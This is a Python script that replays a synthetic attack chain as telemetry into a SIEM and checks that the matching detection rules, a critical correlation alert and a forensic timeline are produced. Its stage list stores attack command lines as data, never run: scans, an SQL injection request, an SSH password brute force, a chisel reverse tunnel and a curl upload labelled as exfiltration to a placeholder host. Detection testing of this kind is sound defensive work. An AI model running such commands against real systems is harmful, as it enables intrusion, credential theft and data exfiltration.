#!/usr/bin/env python3
"""Replay a safe synthetic Kali-style telemetry chain into a running SIEM."""
from __future__ import annotations

import argparse
import json
import sys
import time
import uuid
from datetime import datetime, timezone
from urllib.error import HTTPError, URLError
from urllib.request import Request, urlopen


STAGES = [
    ("nmap", 2001, "Reconnaissance", "nmap -sV 203.0.113.10"),
    ("ffuf", 2003, "Reconnaissance", "ffuf -u https://target.invalid/FUZZ"),
    ("dnsmap", 2008, "Reconnaissance", "dnsmap target.invalid"),
    ("ldapsearch", 5001, "Discovery", "ldapsearch -x -H ldap://directory.invalid -b dc=target,dc=invalid"),
    ("sqlmap", 4001, "Initial Access", "sqlmap -u https://target.invalid/item?id=1 --batch"),
    ("hydra", 1001, "Credential Access", "hydra -l test -P passwords.txt ssh://203.0.113.10"),
    ("chisel", 8401, "Command and Control", "chisel client 203.0.113.10:8080 R:9000:127.0.0.1:9000"),
    ("curl", 8501, "Exfiltration", "curl -T /tmp/lab-artifact https://target.invalid/upload"),
]


def call(url: str, key: str, method: str = "GET", payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = Request(url, data=data, method=method, headers={"X-API-Key": key, "Content-Type": "application/json"})
    with urlopen(req, timeout=20) as response:
        return json.loads(response.read() or b"{}")


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--api-url", default="http://127.0.0.1:8000")
    parser.add_argument("--api-key", required=True, help="Enrolled agent's ingest API key")
    parser.add_argument("--soc-api-key", help="Analyst API key with alert and forensic read permissions (defaults to --api-key)")
    parser.add_argument("--host", required=True, help="Hostname of the enrolled test agent")
    parser.add_argument("--source-ip", default="198.51.100.77", help="Reserved documentation IP used as synthetic source")
    parser.add_argument("--pause", type=float, default=0.4)
    args = parser.parse_args()
    base = args.api_url.rstrip("/")
    read_key = args.soc_api_key or args.api_key
    start = time.time()
    try:
        emitted = []
        for tool, rule, tactic, command in STAGES:
            count = 15 if tool in {"nmap", "ffuf"} else 20 if tool == "dnsmap" else 5 if tool == "hydra" else 1
            for index in range(count):
                now = datetime.now(timezone.utc).isoformat()
                event = {"event_id": str(uuid.uuid4()), "timestamp": now, "host": {"name": args.host}, "source": {"ip": args.source_ip}, "destination": {"ip": "203.0.113.10", "port": (22 + index if tool == "nmap" else 443)}, "process": {"name": tool, "parent_name": "bash", "command_line": command}, "event_category": "process", "event_outcome": "success", "raw_log": command, "labels": {"validation": "synthetic-kali-killchain", "expected_rule": str(rule), "detected_tool": tool, "mitre_tactic": tactic}}
                if tool == "nmap":
                    event.update({"event_category": "network", "event_outcome": "blocked", "network": {"protocol": "tcp", "tcp_flags": "SYN"}})
                elif tool == "ffuf":
                    event.update({"event_category": "web", "http": {"method": "GET", "path": f"/FUZZ-{index}", "status_code": 404, "user_agent": "ffuf/2.1.0"}})
                elif tool == "sqlmap":
                    event.update({"event_category": "web", "http": {"method": "GET", "path": "/item?id=1%20UNION%20SELECT%20username,password", "status_code": 200, "user_agent": "sqlmap/1.8"}})
                elif tool == "dnsmap":
                    event.update({"event_category": "dns", "dns": {"query_name": f"host-{index}.target.invalid", "query_type": "A", "response_code": "NXDOMAIN"}})
                elif tool == "ldapsearch":
                    event.update({"event_category": "process", "event_code": "1"})
                elif tool == "hydra":
                    event.update({"event_category": "authentication", "event_outcome": "failure", "user": {"name": "lab-user"}, "event": {"category": "authentication", "outcome": "failure"}})
                call(f"{base}/api/v1/ingest", args.api_key, "POST", event)
                time.sleep(max(args.pause, 0))
            emitted.append((tool, rule))
        # Ingestion is asynchronous; poll the alert feed for every exact isolated rule and 9001.
        deadline = time.time() + 90
        found = {}
        while time.time() < deadline:
            rows = call(f"{base}/api/v1/alerts?limit=1000", read_key)
            for alert in rows:
                if alert.get("host_name") == args.host:
                    found.setdefault(str(alert.get("rule_id")), alert)
            if all(str(rule) in found for _, rule in emitted) and "9001" in found:
                break
            time.sleep(2)
        missing = [str(rule) for _, rule in emitted if str(rule) not in found]
        if missing:
            raise AssertionError(f"Missing expected isolated rules: {', '.join(missing)}")
        for tool, rule in emitted:
            alert = found[str(rule)]
            if tool.lower() not in (alert.get("detected_tool") or "").lower():
                raise AssertionError(f"Rule {rule} detected_tool was {alert.get('detected_tool')!r}, expected {tool!r}")
        escalation = found["9001"]
        if (escalation.get("severity") != 15):
            raise AssertionError(f"Rule 9001 severity was {escalation.get('severity')}, expected CRITICAL 15")
        if not escalation.get("enrichment"):
            raise AssertionError("Rule 9001 alert lacks IP Tracker enrichment")
        context = call(f"{base}/api/v1/forensics/alerts/{escalation['alert_id']}/context", read_key)
        if len(context.get("timeline", [])) < len(STAGES) or not context.get("process_tree"):
            raise AssertionError("Forensic context did not reconstruct the emitted event timeline/process chain")
        print(f"PASS: {len(STAGES)} isolated rules attributed; Rule 9001 CRITICAL; forensics reconstructed {len(context['timeline'])} timeline entries in {time.time()-start:.1f}s")
        return 0
    except (HTTPError, URLError, TimeoutError, AssertionError, ValueError) as exc:
        print(f"FAIL: {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
